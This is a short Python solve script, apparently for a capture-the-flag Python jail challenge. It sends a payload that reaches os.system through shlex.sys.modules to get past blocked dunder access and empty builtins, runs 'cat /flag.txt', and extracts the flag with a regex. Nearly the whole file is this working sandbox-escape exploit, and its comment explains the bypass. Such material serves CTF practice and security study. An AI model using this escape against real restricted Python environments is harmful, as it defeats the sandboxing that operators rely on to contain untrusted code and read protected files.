import re
import sys

# shlex is imported in jail.py, and shlex imports sys. sys.modules gives os
# without using "_" (dunder access is blocked, __builtins__ is empty).
PAYLOAD = 'shlex.sys.modules["os"].system("cat /flag.txt")'


def main() -> None:
    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()
    data = sys.stdin.buffer.read().decode("utf-8", "replace")
    sys.stdout.write(data)
    sys.stdout.flush()
    m = re.findall(r"Alpaca\{[^}\r\n]*\}", data)
    for flag in m:
        print(flag, file=sys.stderr)
    if not m:
        print("no flag-shaped line in output", file=sys.stderr)


if __name__ == "__main__":
    main()
